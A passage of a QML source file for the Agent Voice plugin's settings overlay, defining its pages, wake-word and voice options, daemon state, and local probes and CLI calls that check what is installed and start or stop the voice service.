import Quickshell
import Quickshell.Io
import Quickshell.Wayland
import QtQuick
import QtQuick.Controls as QQC
import qs.Commons
// Namespaced as well: on Qt 6.12 a bare `Color` resolves to QtQuick's own
// value-type helper, not to the theme, and every colour read through it was
// undefined. Omarchy's own QML writes Commons.Color for the same reason.
import qs.Commons as Commons
import qs.Ui
import "ui"
import "ui/TourSteps.js" as TourSteps
import "ui/DefaultName.js" as DefaultName
import "ui/GuideView.js" as GuideView
import "ui/AgentTint.js" as AgentTint
import "ui/WindowSize.js" as WindowSize
import "pages"

// Agent Voice settings, as a themed overlay.
//
// The bar panel is for glancing at state and the few switches you flip
// often; this is for everything else. It used to be one 560px scrolling page
// of twelve boxes in no particular order -- agent settings in three of them,
// the wake word in four -- and the complaint was the obvious one: settings
// scattered and disconnected. Now a sidebar of pages, each holding one
// subject, in pages/*.qml:
//
//   Overview      what is happening, and anything that needs fixing
//   Agents        every agent across the top, and the chosen one in five
//                 tabs: setup, personality, tools and skills, notes, advanced
//   Communal      the rules and defaults every agent is told
//   Crew map      who may reach whom, and quarantine
//   Chats         saved conversations and this session's, and what is kept
//   Listening     wake word, engine, microphone gate, verifier
//   Conversation  follow-ups, timings, talking over it
//   Voice         speech out, transcription
//   Other settings the readout, privacy, keys, repair and removal
//                 (was "Display" until M26; "display" still opens it)
//   About         this install, diagnostics, updates, who it talks to,
//                 the voice commands
//
// This file holds what every page shares: the settings store, the daemon's
// state, what is on disk, and the functions that launch things. A page gets
// it all as `s`. It is also the permission prompt, because the plugin has
// one overlay entry point and the summon payload picks. The conversation
// view was a second mode here, behind a "Conversation" button on the top
// row, until phase M18 made it the Chats page.
//
// Every value persists through `omarchy bar set duaneoca.agentvoice <key>`
// (ui/SettingsStore), which writes the widget's entry in shell.json -- the
// same file the daemon watches, so a change lands on the next utterance
// without a restart.
Item {
  id: root

  property var shell: null
  property var manifest: null
  property bool opened: false

  // "settings" or "permission". The summon payload picks; an old payload's
  // "history" opens the Chats page (phase M18).
  property string mode: "settings"
  // Which settings page, and an agent for it to open: the Crew map selects
  // the one goTo() names, and the Agents page one just added or put back.
  property string page: "overview"
  property string focusAgent: ""
  // Counts every goTo(), so work that ends late can tell that the person has
  // gone somewhere since (AgentFolders.show).
  property int visits: 0
  // A control on the page to bring into view and mark, by its setting's key:
  // {"page": "conversation", "focus": "maxUtteranceMs"} (phase M24: the
  // limit note's "Raise it"). Set after goTo(), which clears it, so a page
  // reached any other way opens at the top. A page that has no such control
  // ignores it.
  property string focusKey: ""
  // The agent and tab the Agents page shows, kept for the session so leaving
  // the page and coming back finds them where they were. The tab is "setup",
  // "personality", "tools", "notes" or "advanced", or "all" for the All
  // view, which remembers the tab it was opened from.
  // The application agent chosen on their page, by id; "" is the first.
  property string appAgent: ""
  // The one whose Access the page has still to open.
  property string appAccessWanted: ""
  // Its page's, between two showings of it: an approval written and not yet
  // seen in a listing.
  property var appSettling: null
  property var appProposalResults: ({})
  property string detailsAgent: "main"
  property string detailsTab: "setup"
  property string detailsLastTab: "setup"
  onDetailsTabChanged: if (detailsTab !== "all") detailsLastTab = detailsTab
  // Where the chosen agent is in voiceAgents, when it was picked from the
  // roster: two entries with one id (a hand edit) are told apart by it.
  property int detailsAt: -1
  // A note to open on the Notes screen gone to next: {home, name}, or null.
  // Set just before goTo(); the page that opens it clears it, and the next
  // goTo() drops one no page got to use.
  property var noteLink: null
  property bool noteLinkNew: false
  onNoteLinkChanged: noteLinkNew = noteLink !== null
  // "Endpoint" chosen for the main agent with no address typed yet: not in
  // use until there is one, so nothing is saved. Only for this visit to the
  // Agents page. An address without a model is saved and not in use either,
  // and its boxes stay up.
  property bool mainEndpointChosen: false
  readonly property bool mainOnEndpoint: usingEndpoint || mainEndpointChosen
                                         || String(setting("endpointUrl", "")) !== ""
  // Communal's tab (Phases 13, 14): "rules", "skills" or "notes".
  property string communalTab: "rules"
  property var request: ({})
  property int secondsLeft: 0
  // True once a verdict has been sent for the request on screen, so
  // closing the card does not send a second one.
  property bool answered: false
  // Phase M7: an allow goes to the daemon, which checks where it came from
  // and may refuse it. The card stays up until it says, so a refusal is
  // seen rather than an Allow that silently became a no.
  property string answerFor: ""
  // Which summons the card on screen belongs to (see open()).
  property int probeSeq: 0
  property string answerVerdict: ""
  property bool cardExpired: false
  readonly property string expiredWords: "Time ran out. Nothing was changed. Asking again brings the approval card back."
  readonly property string withdrawnWords: "Withdrawn: the turn that asked is over."
  property bool cardWithdrawn: false
  property bool noteExpanded: true
  readonly property bool noteRequest: request.tool === "mcp__agentvoice-crew__notes_write"
                                     || request.tool === "mcp__agentvoice-crew__notes_append"
  property string answerNote: ""
  property bool answerFailed: false

  // Shares the [menu] surface tokens, so themes that style the menu style
  // this too.
  property color background: Commons.Color.menu.background
  property color foreground: Commons.Color.menu.text
  property color borderColor: Commons.Color.menu.border
  property var borderSpec: Border.surfaceSpec("menu", "border", borderColor, Math.max(1, Style.space(2)))
  property color scrim: Commons.Color.menu.scrim
  property color accent: Commons.Color.accent
  property color urgent: Commons.Color.urgent
  // Translucent rather than Qt.darker: darker is dimmer only on a dark
  // theme, and on a light one made every hint as black as the label.
  readonly property color dim: Qt.rgba(foreground.r, foreground.g, foreground.b, 0.6)
  readonly property color faint: Qt.rgba(foreground.r, foreground.g, foreground.b, 0.18)
  property string fontFamily: Style.font.menuFamily

  readonly property var pages: [
    { id: "overview",     label: "Overview",     icon: "\u{f0570}", badge: problems.length > 0 ? String(problems.length) : "" },
    { id: "agents",       label: "Agents",       icon: "\u{f06a9}", badge: agentProblems > 0 || changedOutside("agents") > 0 ? "!" : "" },
    { id: "appagents",    label: "Application Agents", icon: "\u{f03d6}" },
    { id: "communal",     label: "Communal",     icon: "\u{f0849}", badge: changedOutside("communal") > 0 ? "!" : "" },
    { id: "crew",         label: "Crew map",     icon: "\u{f0b58}", badge: crewUnreadable || crewOutsideAt !== "" ? "!" : "" },
    { id: "chats",        label: "Chats",        icon: "\u{f0822}" },
    { id: "listening",    label: "Listening",    icon: "\u{f036c}" },
    { id: "conversation", label: "Conversation", icon: "\u{f0b79}" },
    { id: "voice",        label: "Voice and sounds",        icon: "\u{f057e}" },
    { id: "other",        label: "Other settings", icon: "\u{f0493}" },
    { id: "about",        label: "About",        icon: "\u{f02fd}" }
  ]

  // --- settings ---------------------------------------------------------------
  // An overlay is not a bar widget, so it has no `settings` property injected.
  // The store reads shell.json itself, shows a change the moment it is made,
  // and writes one at a time; see ui/SettingsStore.
  SettingsStore {
    id: store
    defaults: root.defaults
  }
  readonly property alias store: store

  // Adding, removing and restoring agent folders, for every page that does
  // it; here so an operation and its Undo outlive the page that started it.
  AgentFolders {
    id: folders
    s: root
  }
  readonly property alias folders: folders
  readonly property var cfg: store.view

  // The manifest's defaults, for the "reset" links. Read from the file rather
  // than from `manifest`, which the shell does not always pass.
  property var defaults: ({})
  // Its schema too: an offer the Guide makes is checked against it again
  // before Apply writes it (W5).
  property var schema: []
  property string version: ""
  FileView {
    path: String(Qt.resolvedUrl("manifest.json")).replace(/^file:\/\//, "")
    printErrors: false
    onLoaded: {
      try {
        var m = JSON.parse(text())
        root.defaults = (m.barWidget && m.barWidget.defaults) || {}
        root.schema = (m.barWidget && Array.isArray(m.barWidget.schema)) ? m.barWidget.schema : []
        root.version = String(m.version || "")
      } catch (e) {}
    }
  }

  function setting(key, fallback) { return store.get(key, fallback) }
  function put(key, value) { store.set(key, value) }
  // What comes out of a file and not from the person's own click (the trash).
  function putFromFile(key, value) { store.set(key, value, true) }
  // The Approve button of the application agent `id`, and nothing else ever:
  // this is what makes it an approval (ui/SettingsStore.qml).
  function putApproval(list, id) { store.set("appAgentApprovals", list, false, [id]) }
  function changed(key) { return !store.isDefault(key) }
  function resetKey(key) { store.reset(key) }
  // The main agent's settings that are kept by program, in three maps
  // (agentModels, agentEfforts, permissions), so switching Omarchy's default
  // agent and back finds each one's where it left them. A level is a
  // judgement about one program, and a model name means something to one CLI
  // and nothing to the next: neither may follow `omarchy default agent`.
  function mapValue(key, agent) {
    var all = setting(key, {})
    if (!all || typeof all !== "object" || agent === "") return ""
    var v = all[agent]
    return typeof v === "string" ? v : ""
  }
  function putMap(key, agent, value) {
    if (agent === "") return
    var all = {}
    var current = setting(key, {})
    if (current && typeof current === "object")
      for (var k in current) all[k] = current[k]
    var v = String(value).trim()
    if (v === "") delete all[agent]
    else all[agent] = v
    put(key, all)
  }

  readonly property var phraseOptions: [
    "hey computer", "okay computer", "hey agent", "hey claude", "okay claude",
    "hey assistant", "hey machine", "computer"
  ]
  // The four that ship in the wheel, plus anything the user has trained into
  // ~/.local/share/agentvoice/wakewords/. A custom model is the only way to
  // get a phrase openWakeWord was not shipped with.
  property var customModels: []
  readonly property var owwOptions: [
    { label: "hey jarvis",  value: "hey_jarvis" },
    { label: "alexa",       value: "alexa" },
    { label: "hey mycroft", value: "hey_mycroft" },
    { label: "hey marvin",  value: "hey_marvin" }
  ].concat(customModels)
  // Whether openWakeWord is in the environment at all. install.sh does not
  // install it unless asked (--oww): the default engine is Vosk and the daemon
  // falls back to it if openWakeWord is chosen and missing. That fallback is
  // silent from here, though, so the settings would offer an engine that
  // cannot run and then show its model picker, threshold and verifier while
  // Vosk was actually listening.
  property bool owwAvailable: true
  Process {
    id: scanOww
    command: ["bash", "-c",
      "d=\"${XDG_DATA_HOME:-$HOME/.local/share}/agentvoice/venv\"; " +
      "compgen -G \"$d/lib/python*/site-packages/openwakeword\" >/dev/null " +
      "&& echo yes || echo no"]
    stdout: StdioCollector {
      onStreamFinished: root.owwAvailable = String(text).trim() === "yes"
    }
  }

  // The same question for sherpa-onnx, which needs two things: the package
  // and its model folder (install.sh --sherpa fetches both). Either missing
  // and the daemon falls back to Vosk, so either missing is "not installed".
  property bool sherpaAvailable: true
  Process {
    id: scanSherpa
    command: ["bash", "-c",
      "d=\"${XDG_DATA_HOME:-$HOME/.local/share}/agentvoice\"; " +
      "compgen -G \"$d/venv/lib/python*/site-packages/sherpa_onnx\" >/dev/null " +
      "&& [ -f \"$d/models/sherpa-onnx-kws-zipformer-zh-en-3M-2025-12-20/tokens.txt\" ] " +
      "&& echo yes || echo no"]
    stdout: StdioCollector {
      onStreamFinished: root.sherpaAvailable = String(text).trim() === "yes"
    }
  }

  readonly property var crossCheckOptions: [
    { label: "Both agree", value: "both",
      tooltip: "Vosk and Whisper must hear the same name. Fewest false wakes." },
    { label: "Whisper only", value: "whisper",
      tooltip: "Whisper alone, on every short burst: about a second of CPU each, and Vosk is unloaded." },
    { label: "Vosk only", value: "vosk",
      tooltip: "Cheap, but wakes on sound-alikes such as \"Video\" for Theo." }
  ]
  readonly property var engineOptions: [
    { label: "Vosk", value: "vosk",
      tooltip: "Any phrase, and your other agents' names. Weaker at rejecting sound-alikes." },
    { label: root.owwAvailable ? "openWakeWord" : "openWakeWord (not installed)",
      value: "openwakeword",
      tooltip: "Four phrases, better rejection, and a verifier trained on your voice." },
    { label: root.sherpaAvailable ? "sherpa-onnx" : "sherpa-onnx (not installed)",
      value: "sherpa",
      tooltip: "Any phrase and your other agents' names, with far fewer false wakes than Vosk." }
  ]
  // Which voices are actually on disk. install.sh fetches one by default
  // and the one the settings ask for; the rest are 60MB each and arrive
  // only if chosen. Offering all six without saying which are present let
  // someone pick a voice that does not exist, and the only symptom was
  // silence with the reason in a log.
  property var voicesOnDisk: []
  Process {
    id: scanVoices
    command: ["bash", "-c",
      "d=\"${XDG_DATA_HOME:-$HOME/.local/share}/agentvoice/models/piper\"; " +
      "[ -d \"$d\" ] && for f in \"$d\"/*.onnx; do " +
      "[ -e \"$f\" ] && basename \"$f\" .onnx | sed 's/^en_US-//'; done || true; " +
      // The ten Supertonic voices are one model: all of them are here when
      // every file of it is, and none when one is missing.
      "s=\"${XDG_DATA_HOME:-$HOME/.local/share}/agentvoice/models/sherpa-onnx-supertonic-3-tts-int8-2026-05-11\"; " +
      "ok=1; for f in duration_predictor.int8.onnx text_encoder.int8.onnx vector_estimator.int8.onnx " +
      "vocoder.int8.onnx tts.json unicode_indexer.bin voice.bin; do [ -f \"$s/$f\" ] || ok=0; done; " +
      "[ $ok = 1 ] && for g in f m; do for n in 1 2 3 4 5; do echo \"supertonic_$g$n-high\"; done; done; true"]
    stdout: StdioCollector {
      onStreamFinished: {
        var out = []
        var lines = String(text).trim().split("\n")
        for (var i = 0; i < lines.length; i++)
          if (lines[i].trim() !== "") out.push(lines[i].trim())
        root.voicesOnDisk = out
      }
    }
  }

  function voiceLabel(label, value) {
    return root.voicesOnDisk.indexOf(value) >= 0 ? label
                                                 : label + "  (not downloaded)"
  }
  function voiceMissing(value) {
    return root.voicesOnDisk.length > 0 && root.voicesOnDisk.indexOf(value) < 0
  }

  // Every single-speaker English voice in the pinned piper-voices revision.
  // American voices are named without their locale, as they always were;
  // British ones carry it ("en_GB-alan-medium"). Each one is in models.lock.
  // The last ten are Supertonic's, a second engine: one 129MB model holding
  // all of them, pinned in models.lock as its archive.
  readonly property var rawVoiceOptions: [
    { label: "Lessac — female, medium", value: "lessac-medium", gender: "female", accent: "US", quality: "medium", mb: 63 },
    { label: "Lessac — female, low", value: "lessac-low", gender: "female", accent: "US", quality: "low", mb: 63 },
    { label: "Lessac — female, high", value: "lessac-high", gender: "female", accent: "US", quality: "high", mb: 118 },
    { label: "Amy — female, medium", value: "amy-medium", gender: "female", accent: "US", quality: "medium", mb: 63 },
    { label: "Amy — female, low", value: "amy-low", gender: "female", accent: "US", quality: "low", mb: 63 },
    { label: "Kristin — female, medium", value: "kristin-medium", gender: "female", accent: "US", quality: "medium", mb: 63 },
    { label: "HFC — female, medium", value: "hfc_female-medium", gender: "female", accent: "US", quality: "medium", mb: 63 },
    { label: "Kathleen — female, low", value: "kathleen-low", gender: "female", accent: "US", quality: "low", mb: 63 },
    { label: "LJ — female, medium", value: "ljspeech-medium", gender: "female", accent: "US", quality: "medium", mb: 63 },
    { label: "LJ — female, high", value: "ljspeech-high", gender: "female", accent: "US", quality: "high", mb: 118 },
    { label: "Ryan — male, medium", value: "ryan-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Ryan — male, low", value: "ryan-low", gender: "male", accent: "US", quality: "low", mb: 63 },
    { label: "Ryan — male, high", value: "ryan-high", gender: "male", accent: "US", quality: "high", mb: 118 },
    { label: "Joe — male, medium", value: "joe-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "HFC — male, medium", value: "hfc_male-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Bryce — male, medium", value: "bryce-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Danny — male, low", value: "danny-low", gender: "male", accent: "US", quality: "low", mb: 63 },
    { label: "John — male, medium", value: "john-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Kusal — male, medium", value: "kusal-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Mike — male, medium", value: "mike-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Norman — male, medium", value: "norman-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Reza — male, medium", value: "reza_ibrahim-medium", gender: "male", accent: "US", quality: "medium", mb: 63 },
    { label: "Sam — medium", value: "sam-medium", gender: "", accent: "US", quality: "medium", mb: 63 },
    { label: "Alan — male, British, medium", value: "en_GB-alan-medium", gender: "male", accent: "GB", quality: "medium", mb: 63 },
    { label: "Alan — male, British, low", value: "en_GB-alan-low", gender: "male", accent: "GB", quality: "low", mb: 63 },
    { label: "Northern English — male, British, medium", value: "en_GB-northern_english_male-medium", gender: "male", accent: "GB", quality: "medium", mb: 63 },
    { label: "Alba — female, British, medium", value: "en_GB-alba-medium", gender: "female", accent: "GB", quality: "medium", mb: 63 },
    { label: "Cori — female, British, medium", value: "en_GB-cori-medium", gender: "female", accent: "GB", quality: "medium", mb: 63 },
    { label: "Cori — female, British, high", value: "en_GB-cori-high", gender: "female", accent: "GB", quality: "high", mb: 118 },
    { label: "Jenny — female, British, medium", value: "en_GB-jenny_dioco-medium", gender: "female", accent: "GB", quality: "medium", mb: 63 },
    { label: "Southern English — female, British, low", value: "en_GB-southern_english_female-low", gender: "female", accent: "GB", quality: "low", mb: 63 },
    { label: "Supertonic M1 — male, high", value: "supertonic_m1-high", gender: "male", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic M2 — male, high", value: "supertonic_m2-high", gender: "male", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic M3 — male, high", value: "supertonic_m3-high", gender: "male", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic M4 — male, high", value: "supertonic_m4-high", gender: "male", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic M5 — male, high", value: "supertonic_m5-high", gender: "male", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic F1 — female, high", value: "supertonic_f1-high", gender: "female", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic F2 — female, high", value: "supertonic_f2-high", gender: "female", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic F3 — female, high", value: "supertonic_f3-high", gender: "female", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic F4 — female, high", value: "supertonic_f4-high", gender: "female", accent: "US", quality: "high", mb: 129 },
    { label: "Supertonic F5 — female, high", value: "supertonic_f5-high", gender: "female", accent: "US", quality: "high", mb: 129 }
  ]

  readonly property var voiceOptions: {
    var out = []
    for (var i = 0; i < root.rawVoiceOptions.length; i++) {
      var v = root.rawVoiceOptions[i]
      out.push({ label: root.voiceLabel(v.label, v.value), value: v.value })
    }
    return out
  }
  function voiceName(value) {
    for (var i = 0; i < root.rawVoiceOptions.length; i++)
      if (root.rawVoiceOptions[i].value === value)
        return root.rawVoiceOptions[i].label.split(" — ")[0]
    return value
  }
  // How much choosing a voice that is not here downloads, in MB.
  function voiceMb(value) {
    for (var i = 0; i < root.rawVoiceOptions.length; i++)
      if (root.rawVoiceOptions[i].value === value)
        return root.rawVoiceOptions[i].mb
    return 63
  }

  // --- the daemon's state -----------------------------------------------------
  property real levelDb: -99
  // The gate the daemon is using and the room it measured, when the gate
  // follows the room. NaN when there is no reading.
  property real gateDb: NaN
  property real floorDb: NaN
  // What the meters draw as the line: the live gate when it follows the room
  // and the daemon has said what it is, the setting otherwise.
  readonly property real gateInForce: setting("adaptiveGate", false) === true && !isNaN(gateDb)
                                      ? gateDb : setting("micThresholdDb", -38)
  property var typedRefused: null
  property var talkStatus: ({ state: "off", who: "", dropped: null })
  property string vState: "off"
  property string lastTranscript: ""
  property string lastReply: ""
  property string lastWho: ""
  property int lastLatencyMs: 0
  // Published by the daemon, because what a level means depends on what the
  // running agent can honour and only the daemon knows that.
  property string vAgent: ""
  property string permissionLevel: "ask"
  property string vPosture: ""
  // Why the main agent has no program to answer with, and what to do.
  property string vMainProblem: ""
  // What the running agent can honour. All three until the daemon says
  // otherwise, so the choice is not narrowed to two while the service is off;
  // the daemon then holds an agent that cannot ask read-only, and says so.
  property var agentLevels: ["ask", "edits", "trusted"]
  property bool vRemembers: true
  property string vOverriding: ""
  property bool vGoverned: true
  property bool vVerifier: false
  property bool vTakesModel: false
  // Model choices the daemon read from each program itself -- Codex's own
  // list, which changes with its releases. Keyed by program.
  property var modelLists: ({})
  // The effort levels the running agent takes with its model, lowest first,
  // as the daemon works them out. Empty means no effort control.
  property var vEfforts: []
  property bool vEffortsKnown: false
  // The extra agents as the daemon sees them: per name, the effort levels its
  // model takes, the permission levels its program can honour, and why it
  // cannot be woken or cannot answer, if so.
  property var vCrew: []
  // name -> what that agent is doing ("idle", "thinking", "speaking"), with
  // more than one agent.
  property var vLive: ({})
  // Per agent folder: sizes, problems, files changed outside Settings
  // (merged plan, Phases 9 and 10). Never the text.
  property var vAgentFiles: ({})
  // Tasks between agents, from the state file (collab.py): never a brief.
  property var vTasks: []
  // Turns cut at the longest-turn limit today: {date, today, last}, from
  // the state file (phase M2, bug C). Empty from a daemon that does not say.
  property var vLimitHits: ({})
  // The open microphone, from the state file: {who, until}, `until` in epoch
  // seconds; empty when it is closed or the daemon does not say (the popup
  // reads the same field in Panel.qml). Phase M24: the Conversation page's
  // Open mic card.
  property var vOpenMic: ({})
  // Multi-agent M6: {available, why}: whether talking over a reply works
  // now, from the state file; `why` is calibrated, headset, headset-off, off
  // or unknown. Empty when the service is not running or is locked. The
  // Conversation page's status line is drawn from it and nothing else.
  property var vTalkOver: ({})
  // W5: {why, program, running}: whether the Guide can be offered, from the daemon.
  property var vGuide: ({})
  // When this run of the service began and how much memory it and, apart,
  // its agents hold: {started_at, rss_mb, agents_mb, agents_procs}, from the
  // state file (master plan M21). Empty from a daemon that does not say.
  property var vService: ({})
  // Which stages must agree before a wake counts: {mode: first | either |
  // both, closed, blocked (a code), why}, from the state file (master plan
  // M22). `blocked`/`why` say why "both must agree" cannot run, whatever is
  // chosen; `closed` that it is chosen anyway, so wakes are held closed.
  // Empty from a daemon that does not say.
  property var vWakeDecision: ({})
  // {agent id: warning} for agents whose name was measured to be misheard
  // inside an open window, "main" for the main agent (multi-agent M7b). Not
  // an agent's `problem`: that one means it cannot be reached at all.
  property var vNameProblems: ({})
  function nameProblem(id) { return String(vNameProblems[id] || "") }
  // "Send to another agent" (ui/SendSheet.qml), from the conversation view
  // and a chat row. `fromId` is the source's external id ("main" for the
  // main agent), `chatId` a saved chat or "" for this session.
  // For bench/preview targets, which drive its controls.
  readonly property alias sendSheetView: sendSheet
  // Over whichever settings page it was asked from (phase M18: the Chats
  // page and the browser on Communal).
  function openSendSheet(fromId, chatId) {
    if (root.mode !== "settings") return
    sendSheet.open(fromId, chatId)
  }

  // Omarchy's default agent, read from the file `omarchy default agent`
  // writes, so the main agent has a name while the service is stopped.
  property string defaultAgent: ""
  FileView {
    id: defaultAgentFile
    path: root.configHome + "/omarchy/defaults/agent"
    watchChanges: true
    printErrors: false
    onFileChanged: defaultAgentFile.reload()
    onLoaded: root.defaultAgent = String(text()).trim()
    onLoadFailed: root.defaultAgent = ""
  }
  // The names adapters.main_program() takes; any other falls back to
  // Omarchy's default (test_fix_pages.py holds the two together).
  readonly property var programNames: ["claude", "codex", "gemini", "agy", "antigravity", "antigravity-cli", "copilot"]
  // The program the main agent is set to run, under the name the daemon looks
  // up its model, effort and level by: what a change made now will be used
  // with. The one thing those maps are read and written by. Never what is
  // running: after a change of program, or with the service stopped, that is
  // still the one before.
  readonly property string mainKey: {
    var want = String(cfg["mainProgram"] === undefined ? tomlProgram : cfg["mainProgram"] || "").trim()
    return programNames.indexOf(want) >= 0 ? want : defaultAgent
  }
  // The same as this page names programs: Antigravity has three spellings.
  function programId(name) { return String(name).indexOf("antigravity") === 0 ? "agy" : String(name) }
  readonly property string mainProgram: programId(mainKey)
  // Whether what the daemon says of the main agent (its levels, efforts,
  // posture) is about that program.
  readonly property bool mainLive: vAgent !== "" && programId(vAgent) === mainProgram
  // The daemon's fallback file, read under shell.json (runtime.Config): its
  // main_program counts while shell.json has none.
  property string tomlProgram: ""
  FileView {
    id: tomlFile
    path: root.configHome + "/agentvoice/agentvoice.toml"
    watchChanges: true
    printErrors: false
    onFileChanged: tomlFile.reload()
    onLoaded: root.tomlProgram = root.programIn(String(text()))
    onLoadFailed: root.tomlProgram = ""
  }
  function programIn(toml) {
    var section = ""
    var lines = toml.split("\n")
    for (var i = 0; i < lines.length; i++) {
      var head = lines[i].match(/^\s*(\[+)\s*([^\[\]]+?)\s*\]+\s*(#.*)?$/)
      if (head) { section = head[1] === "[" ? head[2] : ""; continue }
      var m = section === "agent" ? lines[i].match(/^\s*main_program\s*=\s*(?:"([^"]*)"|'([^']*)')/) : null
      if (m) return m[1] !== undefined ? m[1] : m[2]
    }
    return ""
  }
  // What the daemon runs, else what it will run.
  readonly property string mainAgent: serviceActive && vAgent !== "" ? vAgent : mainProgram
  // How the main agent sounds, which an extra agent set to "same as the
  // main agent" follows.
  readonly property string mainVoice: String(setting("voice", "lessac-medium"))
  readonly property bool mainSpeaks: setting("speakReplies", true) === true
  readonly property int mainSpeed: Number(setting("voiceSpeed", 100)) || 100
  readonly property bool usingEndpoint: String(setting("endpointUrl", "")) !== ""
                                        && String(setting("endpointModel", "")) !== ""

  // systemd is the authority on whether the daemon is up; the state file only
  // says what it is doing, and a stale one outlives a crashed daemon.
  property bool serviceActive: false
  property bool serviceBusy: false
  property bool engineInstalled: true
  // Why a switch did nothing, when it did nothing. See CLAUDE.md: a control
  // that does nothing must say why.
  property string note: ""

  Process {
    id: enginePresent
    command: ["bash", "-c", "command -v agentvoice >/dev/null && echo yes || echo no"]
    stdout: StdioCollector {
      onStreamFinished: {
        var found = String(text).trim() === "yes"
        if (found && !root.engineInstalled) root.note = ""
        root.engineInstalled = found
      }
    }
  }
  Process {
    id: activeProbe
    command: ["agentvoice", "is-active"]
    stdout: StdioCollector {
      onStreamFinished: { root.serviceActive = String(text).trim() === "yes"; root.serviceKnown = true }
    }
  }
  Timer {
    interval: 2000
    running: root.opened
    repeat: true
    triggeredOnStart: true
    onTriggered: {
      if (!enginePresent.running) enginePresent.running = true
      if (root.engineInstalled) {
        if (!activeProbe.running) activeProbe.running = true
      } else {
        root.serviceActive = false
      }
      // Same recovery as the panel: a first install has no state file to
      // watch, so the watch never attaches and the screen never updates.
      if (root.vState === "off") stateFile.reload()
    }
  }

  // Start or stop the service. The one way in from this screen, so the one
  // guard: no engine, no toggle, and a reason on screen.
  function toggleService() {
    if (!root.engineInstalled) {
      root.note = "The voice engine is not installed yet. Install it from About."
      return
    }
    root.note = ""
    root.serviceBusy = true
    serviceToggle.running = true
  }
  Process {
    id: serviceToggle
    command: ["agentvoice", "toggle"]
    property bool exited: false
    onExited: exited = true
    // `running` going false, not onExited: a spawn that never started emits
    // no exit, and would leave the switch busy for good.
    onRunningChanged: if (!running) {
      root.serviceBusy = false
      if (!exited) root.note = "Could not run `agentvoice`. The engine may have been removed."
      exited = false
      activeProbe.running = true
    }
  }

  // Release or re-engage the microphone, leaving the service warm.
  function toggleMic() {
    if (!root.engineInstalled) {
      root.note = "The voice engine is not installed yet. Install it from About."
      return
    }
    if (!root.serviceActive) return
    root.note = ""
    micToggle.running = true
  }
  Process { id: micToggle; command: ["agentvoice", "mic", "--from", "the settings"] }

  // The readout's preview is not a turn (phase M3).
  property bool vPreview: false
  readonly property bool turnRunning: serviceActive && !vPreview
                                      && (vState === "speaking" || vState === "thinking"
                                          || vState === "transcribing")
  function stopTurn() {
    if (!root.engineInstalled || !root.turnRunning) return
    interrupt.running = true
  }
  Process { id: interrupt; command: ["agentvoice", "interrupt"] }

  // Other settings' Preview (phase M3; the Display page until M26): four seconds of sample text on
  // the readout, published through the daemon's state file so the HUD draws
  // it exactly as it draws a turn. A button that cannot work says why, here,
  // where the page can show it.
  readonly property string hudPreviewBlocked:
    !root.engineInstalled ? "The voice engine is not installed yet."
    : !root.serviceActive ? "Start Agent Voice first: the preview goes through it."
    : root.setting("hud", true) !== true ? "The readout is switched off."
    : root.vState === "locked" ? "Not while the screen is locked."
    : (root.vState === "listening" || root.vState === "off") ? ""
    : "A turn is under way: the readout is showing the real thing."
  function previewHud() {
    if (root.hudPreviewBlocked !== "") return
    hudPreviewer.running = true
  }
  Process { id: hudPreviewer; command: ["agentvoice", "hud-preview"] }

  // "Test my wake word" on the Listening page. The daemon counts wakes
  // instead of answering them and writes wake-test.json beside the state.
  property var vWakeTest: ({})
  readonly property bool wakeTestRunning: serviceActive && String(vWakeTest.status || "") === "running"
  function wakeTest(start) {
    if (!root.serviceActive) return
    wakeTester.command = ["agentvoice", "wake-test", start ? "start" : "stop"]
    wakeTester.running = true
  }
  Process { id: wakeTester; command: ["agentvoice", "wake-test", "start"] }

  // The automatic test: its own process, wake-auto.json beside the state.
  property var vWakeAuto: ({})
  readonly property bool wakeAutoRunning: ["loading", "running"].indexOf(String(vWakeAuto.status || "")) >= 0
  function wakeTestAuto(start) {
    if (!root.engineInstalled) return
    wakeAutoRunner.command = ["agentvoice", "wake-test", start ? "auto" : "auto-stop"]
    wakeAutoRunner.running = true
  }
  Process { id: wakeAutoRunner; command: ["agentvoice", "wake-test", "auto"] }
  FileView {
    id: wakeAutoFile
    path: (Quickshell.env("XDG_RUNTIME_DIR") || "/run/user/1000") + "/agentvoice/wake-auto.json"
    watchChanges: true
    printErrors: false
    onFileChanged: reload()
    onLoadFailed: root.vWakeAuto = ({})
    onLoaded: {
      try { var d = JSON.parse(text()); root.vWakeAuto = (d && typeof d === "object") ? d : ({}) }
      catch (e) { root.vWakeAuto = ({}) }
    }
  }
  // Both test files are also re-read on a clock while the overlay is open:
  // a watcher set up before a file exists never fires for it, which is why
  // the first live test showed nothing at all.
  Timer {
    interval: 1000
    repeat: true
    running: root.opened
    onTriggered: { wakeTestFile.reload(); wakeAutoFile.reload() }
  }
  FileView {
    id: wakeTestFile
    path: (Quickshell.env("XDG_RUNTIME_DIR") || "/run/user/1000") + "/agentvoice/wake-test.json"
    watchChanges: true
    printErrors: false
    onFileChanged: reload()
    onLoadFailed: root.vWakeTest = ({})
    onLoaded: {
      try { var d = JSON.parse(text()); root.vWakeTest = (d && typeof d === "object") ? d : ({}) }
      catch (e) { root.vWakeTest = ({}) }
    }
  }

  // What the service is doing, in words, for the Overview and the cards.
  readonly property string stateLabel: {
    if (!engineInstalled) return "Not installed"
    if (!serviceActive) return "Off"
    if (vState === "locked") return "Closed while the screen is locked"
    if (vState === "capture") return "Listening to you"
    if (vState === "followup") return "Still listening"
    if (vState === "transcribing") return "Transcribing"
    if (vState === "thinking") return "Thinking"
    if (vState === "speaking") return "Speaking"
    if (vState === "listening") return "Waiting for “" + activePhrase + "”"
    if (vState === "yielded") return "Another app is recording"
